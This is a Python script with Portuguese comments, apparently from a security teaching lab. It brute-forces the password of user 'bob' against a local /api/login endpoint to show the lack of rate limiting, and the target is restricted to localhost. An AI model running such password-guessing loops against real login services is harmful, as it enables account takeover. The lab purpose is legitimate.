"""
Ataque 2: Broken Authentication - força bruta de senha
---------------------------------------------------------
Demonstra que, por não haver rate limiting nem bloqueio de conta, é possível
tentar um dicionário inteiro de senhas contra /api/login sem nenhuma
penalidade de tempo ou bloqueio, até acertar a senha fraca do usuário 'bob'.

Uso:
    python attacks/02_broken_auth_bruteforce.py
"""
import os
import time

import requests

API_PORT = os.environ.get("API_PORT", "5000")
if API_PORT not in {"5000", "5001"}:
    raise SystemExit("API_PORT deve ser 5000 ou 5001; o alvo é restrito ao laboratório local.")
BASE_URL = f"http://127.0.0.1:{API_PORT}"

# Dicionário pequeno só para demonstração em laboratório.
WORDLIST = ["123456", "password", "qwerty", "admin123", "bob123", "letmein"]


def main():
    username = "bob"
    print(f"[*] Tentando {len(WORDLIST)} senhas contra o usuário {username!r}, "
          f"sem nenhum atraso entre tentativas...")

    start = time.time()
    rate_limited = False
    for attempt, password in enumerate(WORDLIST, start=1):
        r = requests.post(f"{BASE_URL}/api/login",
                           json={"username": username, "password": password})
        if r.status_code == 429:
            rate_limited = True
        status = "SUCESSO" if r.ok else "falhou"
        print(f"    tentativa {attempt:02d}: senha={password!r:15} -> {status} "
              f"(HTTP {r.status_code})")
        if r.ok:
            elapsed = time.time() - start
            print(f"\n[!] Senha encontrada: {password!r} em {elapsed:.2f}s, "
                  f"{attempt} tentativas, nenhuma bloqueada.")
            return

    if rate_limited:
        print("\n[*] Resultado: o rate limit bloqueou tentativas adicionais.")
    else:
        print("\n[*] Resultado: a senha não estava na wordlist de exemplo.")


if __name__ == "__main__":
    main()
